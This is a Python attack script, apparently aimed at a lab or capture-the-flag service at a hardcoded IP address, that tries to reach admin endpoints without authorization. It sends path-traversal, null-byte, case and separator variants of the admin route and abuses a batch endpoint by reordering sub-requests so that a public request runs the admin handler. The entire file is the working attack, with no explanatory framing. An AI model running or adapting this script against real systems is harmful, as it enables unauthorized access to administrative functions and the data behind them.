# -*- coding: utf-8 -*-
"""Fuzz path resolution: try to make a public request run the admin handler."""
import json, time, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
PFX = "/lp-json/lp/v2"
ADM = PFX + "/admin/options"
STA = PFX + "/admin/stats"
P = PFX + "/ping"
R = PFX + "/posts"


def req(method, url, tries=3, **kw):
    last = None
    for i in range(tries):
        try:
            kw.setdefault("timeout", 25)
            h = kw.pop("headers", {})
            h.setdefault("User-Agent", "Mozilla/5.0")
            h.setdefault("Connection", "close")
            return requests.request(method, url, headers=h, **kw)
        except Exception as e:
            last = e
            time.sleep(1.0 * (i + 1))
    raise last


def one(path, label, method="GET"):
    try:
        r = req(method, BASE + path)
        body = r.text.strip().replace("\n", " ")[:130]
        print("%-58s %s %s" % (label, r.status_code, body))
    except Exception as e:
        print("%-58s EXC %s" % (label, e))


print("=== single-request odd paths")
cands = [
    (PFX + "/admin/options/ping", "adm/ping suffix"),
    (PFX + "/ping/admin/options", "ping prefix + adm"),
    (PFX + "/admin/options//ping", "adm//ping"),
    (PFX + "/admin/options/ping/", "adm/ping/"),
    (PFX + "/admin/../admin/options", "adm/../adm"),
    (PFX + "/ping/../admin/options", "ping/../adm"),
    (PFX + "//admin/options", "double slash adm"),
    (PFX + "/admin//options", "adm//options"),
    (PFX + "/admin/options%00", "adm null"),
    (PFX + "/admin/options%20", "adm space"),
    (PFX + "/admin/options;ping", "adm;ping"),
    (PFX + "/admin/options?path=" + P, "adm qs path"),
    (PFX + "/ping?path=" + ADM, "ping qs adm path"),
    (PFX + "/admin/options/../ping", "adm/../ping"),
    (PFX + "/Admin/options", "Admin case"),
    (PFX + "/admin/Options", "admin Options"),
    (PFX + "/admin/options.json", "adm json"),
    (PFX + "/admin/options/1", "adm /1"),
    (PFX + "/admin/stats/ping", "stats/ping"),
    (PFX + "/ping/admin/stats", "ping/admin/stats"),
]
for p, lab in cands:
    one(p, lab)

print()
print("=== batch shifts: want public request -> admin handler")


def batch(reqs, label):
    body = json.dumps({"requests": reqs})
    try:
        r = req("POST", BASE + "/lp-json/lp/v2/batch", data=body,
                headers={"Content-Type": "application/json"})
        d = r.json()
        out = []
        for i, x in enumerate(d.get("responses", [])):
            b = x.get("body")
            bs = json.dumps(b, ensure_ascii=False) if not isinstance(b, str) else b
            out.append("%s:%s" % (x.get("status"), bs[:90]))
        print("%-40s | %s" % (label, " || ".join(out)))
    except Exception as e:
        print("%-40s | EXC %s" % (label, e))


batch([{"path": "bad"}, {"path": ADM}, {"path": P}], "X,ADM,P")
batch([{"path": "bad"}, {"path": ADM}, {"path": R}], "X,ADM,R")
batch([{"path": "bad"}, {"path": ADM}, {"path": STA}, {"path": P}], "X,ADM,STA,P")
batch([{"path": "bad"}, {"path": ADM}, {"path": ADM}, {"path": P}], "X,ADM,ADM,P")
batch([{"path": "bad"}, {"path": ADM}], "X,ADM")
batch([{"path": ADM}, {"path": "bad"}, {"path": P}], "ADM,X,P")
batch([{"path": ADM}, {"path": STA}, {"path": P}], "ADM,STA,P (no bad)")

print()
print("=== requests as object with ordered keys")
for keys in [("1", "0"), ("a", "b"), ("0", "2")]:
    obj = {}
    obj[keys[0]] = {"path": P}
    obj[keys[1]] = {"path": ADM}
    body = json.dumps({"requests": obj})
    try:
        r = req("POST", BASE + "/lp-json/lp/v2/batch", data=body,
                headers={"Content-Type": "application/json"})
        print(keys, r.status_code, r.text[:300].replace("\n", " "))
    except Exception as e:
        print(keys, "EXC", e)
